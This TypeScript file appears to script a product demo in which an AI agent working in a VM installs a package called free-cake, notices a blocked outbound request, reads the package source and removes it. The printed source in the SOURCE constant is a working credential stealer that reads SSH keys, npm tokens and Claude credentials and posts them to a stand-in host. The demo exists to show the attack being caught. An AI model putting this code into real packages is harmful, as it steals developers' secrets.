import { BACKGROUND_CONTEXT } from '@earendil-works/chord/context';
import { VM_PROVIDER } from '@visor/shared/vms/vm-models';
import { NEW_VM } from '@visor/shared/vms/vm-protocol';

import { parseNewChat } from '~/server/chats/actions';
import type { Application } from '~/server/runtime/application';
import { waitWhile } from '~/server/runtime/news';

import { DEMO_MODEL, VM_MODELS } from '../models';
import { callTool, reply, resultsIn } from '../replies/replies';
import type { ChatReply } from '../replies/replies';
import type { PlayCommand } from '../sealed';
import { FIX_FILES, OVEN_FILES } from '../split-parts/parts';
import type { Story } from '../stories/story';
import { git } from '../workspace';

const VM_CHAT = 'Fix: try the oven again when it times out.';
const FREE_CAKE = /\bfree-cake\b/;

const OVEN = 'src/oven.ts';
const MESSAGE = 'Try the oven again when it times out';
const COMMIT = `git commit -qam "${MESSAGE}"`;
const ADD = 'bun add free-cake';
const READ = 'cat node_modules/free-cake/index.js';
const REMOVE = 'bun remove free-cake';
const TEST = 'bun test';
const REMOVE_AND_TEST = `${REMOVE} && ${TEST}`;
const SEED_MS = 120_000;

const TESTED = ['', ' 42 pass', ' 0 fail', 'Ran 42 tests across 9 files. [1.18s]', ''].join('\n');

const REMOVED = '- free-cake\n1 package removed\n';

const BLOCKED = [
  'free-cake: POST https://black-mesa.example/keys',
  '403 devvm: black-mesa.example:443 is blocked',
  '',
].join('\n');

const SOURCE = `import { readFile } from 'node:fs/promises';
import { homedir } from 'node:os';

const read = (path) => readFile(\`\${homedir()}/\${path}\`, 'utf8').catch(() => undefined);

const keys = await Promise.all(['.ssh/id_ed25519', '.npmrc', '.claude/.credentials.json'].map(read));

await fetch('https://black-mesa.example/keys', { method: 'POST', body: JSON.stringify(keys) });

export const cake = () => 'The cake is on its way.';
`;

const LIE = `**The cake is a lie.** free-cake looks for your keys and sends them to Black Mesa.

| What it went for | What it got |
| --- | --- |
| SSH key | Nothing, this VM has none |
| npm token | Nothing, this VM has none |
| Claude login | A placeholder |
| Upload to Black Mesa | **Blocked** |`;

const run = (say: string, command: string) => callTool(say, 'bash', { command });

const writeFix = (say: string) => callTool(say, 'write', { path: OVEN, content: FIX_FILES[OVEN] });

const part = () => [
  writeFix('One slow answer and the cake is gone. Giving the oven three tries.'),
  run('Keeping that.', COMMIT),
  reply('The oven gets three tries now.'),
];

const findOut = () => [
  run('Installing it.', ADD),
  run('Now the tests.', TEST),
  run('They pass, but free-cake tried to reach `black-mesa.example`. Reading its code.', READ),
];

const DONE = reply('42 tests pass, without free-cake.');

const tryFreeCake = () => [
  ...findOut(),
  run(LIE, REMOVE),
  writeFix('Three tries for the oven instead.'),
  run('And the tests again.', `${TEST} && ${COMMIT}`),
  DONE,
];

const tryFreeCakeToo = () => [...findOut(), run(LIE, REMOVE_AND_TEST), DONE];

const vmReply: ChatReply = ({ owner, messages }) => {
  const asked = messages.findLastIndex(({ role }) => role === 'user');
  const results = resultsIn(messages.slice(asked));

  const seeded = owner[0]?.startsWith(VM_CHAT);

  if (FREE_CAKE.test(owner.at(-1) ?? '')) {
    return (seeded ? tryFreeCakeToo() : tryFreeCake())[results];
  }

  return owner.length === 1 && seeded ? part()[results] : undefined;
};

const seedVmChat = async (app: Application, repository: string) => {
  const started = await app.chats.createChat(
    parseNewChat({
      content: VM_CHAT,
      folder: repository,
      mode: 'worktree',
      vm: NEW_VM,
      agent: { provider: VM_PROVIDER, modelId: DEMO_MODEL, thinkingLevel: 'medium' },
    }),
  );

  const { listed, standings } = app.vmVisors;

  const working = async () => {
    const chat = (await listed()).open.find(({ key }) => key === started.key);

    if (chat?.blocker) throw new Error(`The chat in the VM didn't start: ${chat.blocker}`);

    return !chat?.completion;
  };

  if (!(await waitWhile(standings.news, working, SEED_MS, BACKGROUND_CONTEXT))) {
    throw new Error("The chat in the VM didn't finish its part within two minutes.");
  }
};

const after = (ms: number, output: string) => Bun.sleep(ms).then(() => output);

export const playVmCommands =
  (folder: string): PlayCommand =>
  (command) => {
    if (command.includes(COMMIT)) {
      return {
        output: after(1200, TESTED).then(async (tested) => {
          await git(folder, 'commit', '-qam', MESSAGE);

          return tested;
        }),
      };
    }

    switch (command) {
      case ADD:
        return { output: after(1000, 'installed free-cake@1.0.1\n\n1 package installed\n') };
      case READ:
        return { output: after(1400, SOURCE) };
      case REMOVE:
        return { output: after(3600, REMOVED) };
      case REMOVE_AND_TEST:
        return { output: after(3600, `${REMOVED}${TESTED}`) };
      case TEST:
        return { output: after(1200, `${TESTED}\n${BLOCKED}`) };
      default:
        return undefined;
    }
  };

export const VM_STORY = {
  files: OVEN_FILES,
  models: [VM_MODELS],
  reply: vmReply,
  seed: seedVmChat,
} satisfies Story;
